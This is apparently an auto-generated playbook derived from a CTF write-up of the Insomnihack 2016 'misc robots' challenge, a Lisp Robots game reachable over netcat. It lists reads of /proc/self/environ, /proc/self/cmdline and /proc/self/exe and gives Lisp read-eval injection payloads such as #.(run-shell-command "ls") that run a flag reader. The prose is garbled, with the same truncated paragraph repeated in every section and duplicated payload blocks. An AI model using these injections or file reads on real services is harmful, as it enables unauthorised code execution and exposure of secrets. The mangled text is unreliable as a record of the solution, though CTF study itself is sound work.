# misc robots

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B5E2ABA65F8DC2C8`
> Repository: p4-team/ctf
> Original path: 2016-03-18-insomnihack-final/misc_robots/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2016-03-18-insomnihack-final/misc_robots/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** 2016 03 18 Insomnihack Final
**Difficulty:** 

## Description

ENG PL We get netcat address where we can play a game after connecting. The game was: https://en.wikipedia.org/wiki/Robots_%28computer_game%29 The goal of the game was to avoid robots chasing our character and cause them to crash into each other. After winning the game we get the ability to read contents of the file in the filesystem. With this power we proceed with reading: Reading cmdline was very interesting since it told us that the game is written in LISP and we also got the name of the script. Therefore we read the contents of the script: And we started with analysis of this code to check for some vulnerabilities. There are only 3 places where we provide input so we focused on those. T

## Concept

ENG PL We get netcat address where we can play a game after connecting. The game was: https://en.wikipedia.org/wiki/Robots_%28computer_game%29 The goal of the game was to avoid robots chasing our character and cause them to crash into each other. After winning the game we get the ability to read contents of the file in the filesystem. With this power we proceed with reading: Reading cmdline was very interesting since it told us that the game is written in LISP and we also got the name of the script. Therefore we read the contents of the script: And we started with analysis of this code to check for some vulnerabilities. There are only 3 places where we provide input so we focused on those. T

## Objective

Reproduce the documented solution for misc robots and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Robots (misc)
- Robots (misc) (command 2)
- Robots (misc) (command 3)

## Tools

netcat, file

## Phases

### analysis: Robots (misc)

ENG PL We get netcat address where we can play a game after connecting. The game was: https://en.wikipedia.org/wiki/Robots_%28computer_game%29 The goal of the game was to avoid robots chasing our character and cause them to crash into each other. After winning the game we get the ability to read contents of the file in the filesystem. With this power we proceed with reading: Reading cmdline was very interesting since it told us that the game is written in LISP and we also got the name of the scr

```bash
/proc/self/environ
/etc/rsyslog.conf
/proc/self/cmdline
/proc/self/exe
```

**Expected:** #.(lisp_code)
...
#.(run-shell-command "ls")
...
#.(run-shell-command "./getflag/read_flag")
...
#.(lisp_code)
...
#.(run-shell-command "ls")
...
#.(run-shell-command "./getflag/read_flag")

### analysis: Robots (misc) (command 2)

ENG PL We get netcat address where we can play a game after connecting. The game was: https://en.wikipedia.org/wiki/Robots_%28computer_game%29 The goal of the game was to avoid robots chasing our character and cause them to crash into each other. After winning the game we get the ability to read contents of the file in the filesystem. With this power we proceed with reading: Reading cmdline was very interesting since it told us that the game is written in LISP and we also got the name of the scr

Documented artifact:
> robots.lisp
(import 'charset:utf-8 'keyword)

; Original code: http://landoflisp.com/robots.lisp

; To get the flag you'll have to get a shell...

(defun readfile (file)
  (let ((in (open file :if-does-not-exist nil)))
    (when in
      (loop for line = (read-line in nil)
            while line do (format t "~a~%" line))
      (close in))))

(defun win ()
  (format t (colorize 'green "~%Congratulations, you won!!!"))
  (loop
    (format t "~%What do you want to do?")
    (format t "~%~{~a to read a file, ~a to play again, ~a to quit~}~%> "
            (mapcar (lambda (x) (colorize 'green x)) '("r" "c" "q")))
    (setq c (read))
    (ccase c
           ('r (progn
                 (format t "File? (FYI flag is not in \"flag\", \"key\", etc.)~%> ")
                 (readfile (read-line))))
           ('c (return 1))
           ('q (return 0)))))

(defun fail ()
  (format t (colorize 'red "You lost!")) 0)

(defun colorize (color text)
  (setq colors '((gray . 30)

**Expected:** #.(lisp_code)
...
#.(run-shell-command "ls")
...
#.(run-shell-command "./getflag/read_flag")
...
#.(lisp_code)
...
#.(run-shell-command "ls")
...
#.(run-shell-command "./getflag/read_flag")

### analysis: Robots (misc) (command 3)

ENG PL We get netcat address where we can play a game after connecting. The game was: https://en.wikipedia.org/wiki/Robots_%28computer_game%29 The goal of the game was to avoid robots chasing our character and cause them to crash into each other. After winning the game we get the ability to read contents of the file in the filesystem. With this power we proceed with reading: Reading cmdline was very interesting since it told us that the game is written in LISP and we also got the name of the scr

```bash
/proc/self/environ
/etc/rsyslog.conf
/proc/self/cmdline
/proc/self/exe
```

**Expected:** #.(lisp_code)
...
#.(run-shell-command "ls")
...
#.(run-shell-command "./getflag/read_flag")
...
#.(lisp_code)
...
#.(run-shell-command "ls")
...
#.(run-shell-command "./getflag/read_flag")

## Source

- Repository: `p4-team/ctf`
- Path: `2016-03-18-insomnihack-final/misc_robots/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2016-03-18-insomnihack-final/misc_robots/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
